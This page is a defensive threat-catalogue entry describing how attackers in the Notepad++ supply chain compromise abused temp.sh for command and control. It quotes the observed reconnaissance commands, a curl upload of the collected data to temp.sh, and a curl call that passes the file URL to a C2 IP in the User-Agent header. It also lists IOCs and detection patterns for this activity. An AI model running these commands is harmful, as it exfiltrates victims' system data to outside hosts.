[Catalogue](../README.md) / [Threat vectors](README.md)

# LOLC2 service abuse via temp.sh

*Threat vector · `threat::1.0` · version 1 · modified 2026-02-09 · TLP:CLEAR*

## Executive Summary

Attackers are leveraging temp.sh, a legitimate temporary file-sharing service,
as a Living-Off-the-Land Command and Control (LOLC2) infrastructure. This
technique was observed in the Notepad++ supply chain attack, where adversaries
used the service to exfiltrate system information and establish covert
communication channels that blend with legitimate network traffic.

## Technique Overview

The LOLC2 technique abuses temp.sh's legitimate functionality to:
1. Act as an intermediary storage location for collected system information
2. Facilitate data exfiltration through a trusted, legitimate service
3. Enable indirect C2 communication by embedding temp.sh URLs in unusual HTTP headers
4. Evade detection by leveraging services that appear benign to network monitoring tools

## Attack Sequence

The attack follows a three-step process that was observed in both chains #1 and #2
of the Notepad++ supply chain compromise:

### Step 1: System Information Collection

The attacker executes shell commands to collect reconnaissance data from the
compromised system:

**Initial variant**:
```
cmd /c whoami&&tasklist > 1.txt
```

**Evolved variant**:
```
cmd /c "whoami&&tasklist&&systeminfo&&netstat -ano" > a.txt
```

**Split execution variant**:
Multiple separate commands writing to a.txt, including:
- User identification (whoami)
- Running processes (tasklist)
- System configuration (systeminfo)
- Network connections (netstat -ano)

### Step 2: Data Upload to temp.sh

Collected system information is uploaded to temp.sh using curl.exe:

```
curl.exe -F "file=@1.txt" -s https://temp.sh/upload
```

Or with the evolved filename:
```
curl.exe -F "file=@a.txt" -s https://temp.sh/upload
```

The temp.sh service responds with a URL where the uploaded file can be accessed
(e.g., https://temp.sh/ZMRKV/1.txt).

### Step 3: URL Transmission via User-Agent Header

The attacker sends the temp.sh URL back to their C2 server by embedding it in
an HTTP User-Agent header - an unusual and suspicious behavior:

```
curl.exe --user-agent "https://temp.sh/ZMRKV/1.txt" -s http://45.76.155[.]202
```

Alternative C2 endpoints observed:
- http://45.76.155[.]202/list
- https://self-dns.it[.]com/list

## Technical Analysis

### Why temp.sh?

Attackers selected temp.sh for several strategic reasons:

1. **Legitimate Service**: temp.sh is a genuine, widely-used temporary file
   sharing platform, making connections appear benign
2. **HTTPS Traffic**: All communications use encrypted HTTPS, hindering
   inspection
3. **No Authentication Required**: The service requires no account creation
   or authentication
4. **Temporary Nature**: Files are automatically deleted after a period,
   reducing forensic evidence
5. **Infrastructure Separation**: The attacker's C2 infrastructure remains
   separate from the exfiltration channel

### User-Agent Header Abuse

The use of temp.sh URLs in User-Agent headers is particularly noteworthy:

- **Purpose**: Notifies the C2 server where to retrieve the uploaded system
  information
- **Unusual Behavior**: User-Agent strings should contain browser/client
  identification, not URLs
- **Detection Opportunity**: This anomaly is detectable through network
  monitoring and HTTP header analysis
- **Stealth Attempt**: Avoids direct connections between compromised host
  and attacker infrastructure

## Indicators of Compromise (IOCs)

### Network Indicators

**temp.sh Communication Patterns**:
```
- DNS queries for temp.sh
- HTTPS POST requests to https://temp.sh/upload
- HTTPS GET requests to https://temp.sh/* URLs
```

**C2 Infrastructure (from Notepad++ attack)**:
```
- 45.76.155[.]202
- self-dns.it[.]com
```

### Host-Based Indicators

**Process Activity**:
- curl.exe executions with temp.sh domain
- cmd.exe spawning system information collection commands
- File creation in user-writable locations (1.txt, a.txt)

**Command Line Patterns**:
```
curl.exe -F "file=@*" -s https://temp.sh/upload
curl.exe --user-agent "https://temp.sh/*" -s http://*
cmd /c whoami&&tasklist
cmd /c "whoami&&tasklist&&systeminfo&&netstat -ano"
```

## Detection Opportunities

### Network Detection

1. **DNS Monitoring**:
   - Alert on DNS resolutions for temp.sh from unexpected hosts
   - Correlate temp.sh lookups with subsequent command execution activity

2. **HTTP/HTTPS Inspection**:
   - Monitor for User-Agent headers containing URLs (especially temp.sh URLs)
   - Detect POST requests to https://temp.sh/upload
   - Identify patterns of upload followed by suspicious C2 communication

3. **Traffic Analysis**:
   - Look for small file uploads to temp.sh followed by connections to
     suspicious IPs
   - Baseline normal temp.sh usage and alert on deviations

### Host Detection

4. **Process Monitoring**:
   - Monitor curl.exe executions with -F (file upload) parameter
   - Alert on curl.exe with --user-agent parameter containing URLs
   - Track cmd.exe spawning reconnaissance commands

5. **Command Line Analysis**:
   - Detect command chains combining whoami, tasklist, systeminfo, netstat
   - Look for output redirection to temporary files (*.txt)
   - Identify curl.exe usage patterns associated with file exfiltration

6. **File System Monitoring**:
   - Monitor creation of reconnaissance output files (1.txt, a.txt) in
     user directories
   - Track short-lived files that are created, uploaded, and deleted

### Kaspersky Detection

Kaspersky detects this activity with the **lolc2_connection_activity_network** rule,
which identifies:
- Connections to known LOLC2 services
- Unusual HTTP header patterns
- File sharing service abuse for C2 purposes

## Mitigation Recommendations

### Immediate Actions

1. **Network Controls**:
   - Consider blocking or monitoring connections to temp.sh if not required
     for business operations
   - Implement SSL/TLS inspection for file-sharing services
   - Alert on curl.exe network activity to file-sharing platforms

2. **Host-Based Controls**:
   - Restrict curl.exe execution to authorized users/applications
   - Monitor and alert on reconnaissance command execution
   - Implement application control policies

### Long-term Measures

3. **Detection Enhancement**:
   - Deploy behavioral detection for unusual User-Agent strings
   - Implement anomaly detection for HTTP client tool usage
   - Create baselines for normal file-sharing service usage

4. **Network Segmentation**:
   - Limit outbound HTTPS connections from sensitive systems
   - Implement egress filtering for workstations
   - Use DNS filtering to block or alert on suspicious services

5. **Security Awareness**:
   - Educate users about legitimate vs. malicious use of file-sharing services
   - Train SOC analysts on LOLC2 techniques and detection methods

## MITRE ATT&CK Mapping

### T1071.001 - Application Layer Protocol: Web Protocols

Attackers use HTTPS protocol to communicate with temp.sh for file uploads and
with C2 infrastructure for command and control, blending malicious traffic with
legitimate web communications.

### T1567.002 - Exfiltration Over Web Service: Exfiltration to Cloud Storage

System information is exfiltrated by uploading to temp.sh, a legitimate cloud-based
file-sharing service, enabling data theft through a trusted platform that evades
traditional DLP controls.

### T1082 - System Information Discovery

Attackers collect system configuration, user context, running processes, and
network connections to understand the compromised environment and inform further
attack decisions.

## Evolution and Variants

The technique showed evolution during the Notepad++ campaign:

**Early Phase (July-August 2025)**:
- Simple collection: whoami&&tasklist
- Single output file: 1.txt

**Later Phase (September-October 2025)**:
- Enhanced collection: whoami&&tasklist&&systeminfo&&netstat -ano
- Different filename: a.txt
- More comprehensive reconnaissance

This evolution demonstrates attacker adaptation and refinement of techniques
over time.

## Threat Context

### Living-Off-the-Land C2

This technique represents a growing trend in adversary tradecraft:

- **Service Abuse**: Legitimate services become unwitting accomplices in attacks
- **Detection Evasion**: Trusted platforms bypass reputation-based security controls
- **Infrastructure Resilience**: Attackers use services maintained by third parties
- **Cost Reduction**: No need to maintain dedicated exfiltration infrastructure

### Related LOLC2 Services

Other legitimate services commonly abused for C2 include:
- Pastebin and similar text-sharing sites
- Cloud storage providers (Google Drive, Dropbox)
- Messaging platforms (Discord, Telegram, Slack)
- Code repositories (GitHub, GitLab)
- DNS services and TXT records

## Conclusion

The abuse of temp.sh for LOLC2 demonstrates sophisticated adversary tradecraft
that blends malicious activity with legitimate services. Organizations must
implement multi-layered detection focusing on behavioral anomalies rather than
relying solely on reputation-based security controls. The unusual User-Agent
header manipulation provides a strong detection signal that should be prioritized
in network monitoring configurations.

## References

- Kaspersky Securelist: "Notepad++ Supply Chain Attack" (February 2026)
- Rapid7 Research: "Notepad++ Supply Chain Compromise Analysis" (February 2026)
- temp.sh service: https://temp.sh/

| Property | Value |
| --- | --- |
| Criticality | Medium |
| Severity | Moderate incident |
| Kill chain | Command & Control |
| Surface | Windows::Desktop |
| ATT&CK | [`T1071.001`](https://attack.mitre.org/techniques/T1071/001) Application Layer Protocol: Web Protocols<br>[`T1567.002`](https://attack.mitre.org/techniques/T1567/002) Exfiltration Over Web Service: Exfiltration to Cloud Storage<br>[`T1082`](https://attack.mitre.org/techniques/T1082) System Information Discovery |
| Detection coverage | 1 objective, 0 rules |

**On this page:** [Assessment](#assessment) · [Surface](#surface) · [ATT&CK techniques](#attck-techniques) · [Chaining](#chaining) · [Detection coverage](#detection-coverage) · [References](#references) · [Metadata](#metadata)

## Assessment

**Criticality: Medium**. A Medium priority incident may affect public health or safety, national security, economic security, foreign relations, civil liberties, or public confidence.

**Terrain:** Organizations and environments where adversaries have established initial access
and are attempting to maintain covert command and control communications while
evading network detection. This technique targets environments where outbound
HTTPS traffic to legitimate file-sharing services is allowed, enabling attackers
to blend malicious traffic with normal business operations. Particularly relevant
in environments with developer workstations, laptops, and systems with curl.exe
or similar HTTP client tools available.

**Kill chain** (phase 8 of 18, stage Initial Foothold): … Persistence → Defense Evasion → **Command & Control** → Pivoting → Discovery …

```mermaid
flowchart TB
    accTitle: Kill-chain position
    accDescr: The threat's own phase, and the phases of the threats chained to it.
    subgraph lane1["Initial Foothold"]
        direction LR
        kc1(["Reconnaissance"])
        kc2(["Weaponization"])
        kc3(["Delivery<br>Notepad++ supply chain<br>attack"])
        kc4(["Social Engineering"])
        kc5(["Exploitation"])
        kc6(["Persistence"])
        kc7(["Defense Evasion"])
        kc8(["Command & Control<br>this threat"])
    end
    subgraph lane2["Network Propagation"]
        direction LR
        kc9(["Pivoting"])
        kc10(["Discovery"])
        kc11(["Privilege Escalation"])
        kc12(["Execution"])
        kc13(["Credential Access"])
        kc14(["Lateral Movement"])
    end
    subgraph lane3["Action on Objectives"]
        direction LR
        kc15(["Collection"])
        kc16(["Exfiltration"])
        kc17(["Impact"])
        kc18(["Objectives"])
    end
    kc1 --> kc2
    kc2 --> kc3
    kc3 --> kc4
    kc4 --> kc5
    kc5 --> kc6
    kc6 --> kc7
    kc7 --> kc8
    kc9 --> kc10
    kc10 --> kc11
    kc11 --> kc12
    kc12 --> kc13
    kc13 --> kc14
    kc15 --> kc16
    kc16 --> kc17
    kc17 --> kc18
    lane1 --> lane2 --> lane3
    classDef phase fill:#f9fafb,stroke:#d0d5dd,color:#475467
    classDef focus stroke-width:3px
    class kc1,kc2,kc3,kc4,kc5,kc6,kc7,kc8,kc9,kc10,kc11,kc12,kc13,kc14,kc15,kc16,kc17,kc18 phase
    class kc8 focus
    classDef current fill:#eff8ff,stroke:#1570ef,color:#102a56,stroke-width:3px
    class kc8 current
    classDef related fill:#f5faff,stroke:#84caff,color:#194185
    class kc3 related
    style lane1 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
    style lane2 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
    style lane3 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
```

*Shapes:* stadium = kill-chain phase; bold outline = this page. *Colours:* blue = this threat vector; light blue = a threat vector chained to it.

| Dimension | Assessment | Description |
| --- | --- | --- |
| Severity | Moderate incident | A cyber attack on a small organisation, or which poses a considerable risk to a medium-sized organisation, or preliminary indications of cyber activity against a large organisation or the government. |
| Impact | Data Breach<br>Reputational Damages | Non-public information has been accessed from the outside, and successfully extracted.<br>Damages to the organization public view may be achieved by using directly the access gained, or indirectly with data gathered. |
| Leverage | Information Disclosure<br>Dwelling | Threat action intending to read a file that one was not granted access to, or to read data in transit.<br>Active or passive extended presence in the target, which performs adversarial operations continuously. |
| Viability | Likely | Probable (probably) - 55-80% |
| Kill chain | Command & Control | Techniques that allow attackers to communicate with controlled systems within a target network. |

## Surface

| Surface | Description |
| --- | --- |
| Windows::Desktop | Microsoft Windows desktop editions |

## ATT&CK techniques

| Technique | Name | Tactics | Detected by | Summary |
| --- | --- | --- | --- | --- |
| [`T1082`](https://attack.mitre.org/techniques/T1082) | System Information Discovery | Discovery | *No rule* | An adversary may attempt to get detailed information about the operating system and hardware, including version, patches, hotfixes, service packs, and architecture. |
| [`T1071.001`](https://attack.mitre.org/techniques/T1071/001) | Application Layer Protocol: Web Protocols | Command and Control | [Shai-Hulud Anomalous npm Package Publish from Non-Baseline Identity](../rules/shai-hulud-anomalous-npm-package-publish-from-non-baseline-identity.md)<br>[Shai-Hulud Bulk Credential-Candidate File Access on Developer Hosts](../rules/shai-hulud-bulk-credential-candidate-file-access-on-developer-hosts.md)<br>[Shai-Hulud Developer Secret-File Access Followed by Outbound Egress](../rules/shai-hulud-developer-secret-file-access-followed-by-outbound-egress.md)<br>[Shai-Hulud Known On-Disk and Network Indicator Match](../rules/shai-hulud-known-on-disk-and-network-indicator-match.md)<br>[Shai-Hulud Large Encoded Payload in Outbound HTTP from Developer or Build Hosts](../rules/shai-hulud-large-encoded-payload-in-outbound-http-from-developer-or-build-hosts.md)<br>[Shai-Hulud Package Manager Install Spawning Suspicious Child Processes](../rules/shai-hulud-package-manager-install-spawning-suspicious-child-processes.md)<br>[Shai-Hulud Unexpected GitHub Repository or Workflow Creation](../rules/shai-hulud-unexpected-github-repository-or-workflow-creation.md) | Adversaries may communicate using application layer protocols associated with web traffic to avoid detection/network filtering by blending in with existing traffic. |
| [`T1567.002`](https://attack.mitre.org/techniques/T1567/002) | Exfiltration Over Web Service: Exfiltration to Cloud Storage | Exfiltration | [Shai-Hulud Anomalous npm Package Publish from Non-Baseline Identity](../rules/shai-hulud-anomalous-npm-package-publish-from-non-baseline-identity.md)<br>[Shai-Hulud Bulk Credential-Candidate File Access on Developer Hosts](../rules/shai-hulud-bulk-credential-candidate-file-access-on-developer-hosts.md)<br>[Shai-Hulud Developer Secret-File Access Followed by Outbound Egress](../rules/shai-hulud-developer-secret-file-access-followed-by-outbound-egress.md)<br>[Shai-Hulud Known On-Disk and Network Indicator Match](../rules/shai-hulud-known-on-disk-and-network-indicator-match.md)<br>[Shai-Hulud Large Encoded Payload in Outbound HTTP from Developer or Build Hosts](../rules/shai-hulud-large-encoded-payload-in-outbound-http-from-developer-or-build-hosts.md)<br>[Shai-Hulud Package Manager Install Spawning Suspicious Child Processes](../rules/shai-hulud-package-manager-install-spawning-suspicious-child-processes.md)<br>[Shai-Hulud Unexpected GitHub Repository or Workflow Creation](../rules/shai-hulud-unexpected-github-repository-or-workflow-creation.md) | Adversaries may exfiltrate data to a cloud storage service rather than over their primary command and control channel. |

## Chaining

```mermaid
flowchart LR
    accTitle: Threat chaining of LOLC2 service abuse via temp.sh
    accDescr: Threat vectors linked by chaining relations, grouped by kill-chain phase.
    subgraph lane1["Delivery"]
        thr2{{"Notepad++ supply chain<br>attack"}}
    end
    subgraph lane2["Command & Control"]
        thr1{{"LOLC2 service abuse via<br>temp.sh"}}
    end
    thr2 ==>|"implemented"| thr1
    classDef threat fill:#fdecea,stroke:#b42318,color:#3d0c09
    classDef focus stroke-width:3px
    class thr1,thr2 threat
    class thr1 focus
    style lane1 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
    style lane2 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
```

*Shapes:* hexagon = threat vector; bold outline = this page. *Lines:* thick line = composition.

### Chaining relations

| Relation | Threat vector | Family | Meaning |
| --- | --- | --- | --- |
| `implements` | [Notepad++ supply chain attack](notepad-supply-chain-attack.md) | atomicity | This technique was implemented in the Notepad++ supply chain attack (chains #1 and #2) where attackers used temp.sh as a Living-Off-the-Land C2 service to exfiltrate system information and communicate with their command and control infrastructure through legitimate file sharing services. |

## Detection coverage

```mermaid
flowchart LR
    accTitle: Detection coverage of LOLC2 service abuse via temp.sh
    accDescr: Threat vectors on the left are detected by the objectives, signals and rules to their right.
    subgraph lane1["Threat vectors"]
        thr1{{"LOLC2 service abuse via<br>temp.sh"}}
        thr2{{"Notepad++ supply chain<br>attack"}}
        thr3{{"Malicious NSIS installer<br>deployment"}}
        thr4{{"ProShow vulnerability<br>exploitation for payload<br>delivery"}}
        thr5{{"Lua interpreter shellcode<br>execution"}}
        thr6{{"Chrysalis backdoor<br>deployment via DLL<br>sideloading"}}
        thr7{{"Cobalt Strike Beacon<br>deployment via Metasploit<br>downloader"}}
        thr8{{"System reconnaissance via<br>shell commands in supply<br>chain attack"}}
        thr9{{"Registry autorun<br>persistence from temporary<br>folders"}}
    end
    subgraph lane2["Detection objectives"]
        obj1(["Detect Notepad++ Supply<br>Chain Compromise Activity"])
    end
    subgraph lane3["Signals"]
        sig1(("NSIS Installer Deployment<br>from Notepad++ Updater"))
        sig2(("System Reconnaissance<br>Commands Following<br>Software Update"))
        sig3(("Data Exfiltration to<br>temp.sh Web Service"))
        sig4(("Suspicious DLL<br>Side-Loading and<br>Exploit-Based Execution"))
        sig5(("Cobalt Strike Beacon C2<br>Communication"))
    end
    thr2 --> obj1
    thr3 --> obj1
    thr4 --> obj1
    thr5 --> obj1
    thr6 --> obj1
    thr7 --> obj1
    thr8 --> obj1
    thr1 --> obj1
    thr9 --> obj1
    obj1 --> sig1
    obj1 --> sig2
    obj1 --> sig3
    obj1 --> sig4
    obj1 --> sig5
    classDef threat fill:#fdecea,stroke:#b42318,color:#3d0c09
    classDef objective fill:#fff4e5,stroke:#b54708,color:#3d1d02
    classDef signal fill:#eaf2fd,stroke:#1d4ed8,color:#0b1f4d
    classDef focus stroke-width:3px
    class thr1,thr2,thr3,thr4,thr5,thr6,thr7,thr8,thr9 threat
    class obj1 objective
    class sig1,sig2,sig3,sig4,sig5 signal
    class thr1 focus
    style lane1 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
    style lane2 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
    style lane3 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
```

*Shapes:* hexagon = threat vector; stadium = detection objective; circle = detection signal; bold outline = this page.

### Related objects

| Type | Object | Direction |
| --- | --- | --- |
| Objective | [Detect Notepad++ Supply Chain Compromise Activity](../objectives/detect-notepad-supply-chain-compromise-activity.md) | Downstream |
| Signal | [Cobalt Strike Beacon C2 Communication](../objectives/detect-notepad-supply-chain-compromise-activity.md#cobalt-strike-beacon-c2-communication) | Downstream |
| Signal | [Data Exfiltration to temp.sh Web Service](../objectives/detect-notepad-supply-chain-compromise-activity.md#data-exfiltration-to-tempsh-web-service) | Downstream |
| Signal | [NSIS Installer Deployment from Notepad++ Updater](../objectives/detect-notepad-supply-chain-compromise-activity.md#nsis-installer-deployment-from-notepad-updater) | Downstream |
| Signal | [Suspicious DLL Side-Loading and Exploit-Based Execution](../objectives/detect-notepad-supply-chain-compromise-activity.md#suspicious-dll-side-loading-and-exploit-based-execution) | Downstream |
| Signal | [System Reconnaissance Commands Following Software Update](../objectives/detect-notepad-supply-chain-compromise-activity.md#system-reconnaissance-commands-following-software-update) | Downstream |

## References

| Kind | Key | Reference |
| --- | --- | --- |
| Public | 1 | [https://securelist.com/notepad-supply-chain-attack/115382/](https://securelist.com/notepad-supply-chain-attack/115382/) |
| Public | 2 | [https://www.rapid7.com/blog/post/2026/02/03/notepad-plus-plus-supply-chain-compromise/](https://www.rapid7.com/blog/post/2026/02/03/notepad-plus-plus-supply-chain-compromise/) |
| Public | 3 | [https://temp.sh/](https://temp.sh/) |

## Metadata

| Field | Value |
| --- | --- |
| UUID | `bf30d882-9b96-403a-9a47-83a2981fc526` |
| Schema | `threat::1.0` |
| Version | `1` |
| Created | `2026-02-09` |
| Modified | `2026-02-09` |
| TLP | clear (`TLP:CLEAR`) |
| Organisation | EC DIGIT CSOC (`56b0a0f0-b0bc-47d9-bb46-02f80ae2065a`) |

<!-- Generated by opentide (opentide generate docs). Edit the object's YAML instead: this page is rewritten on every run. -->
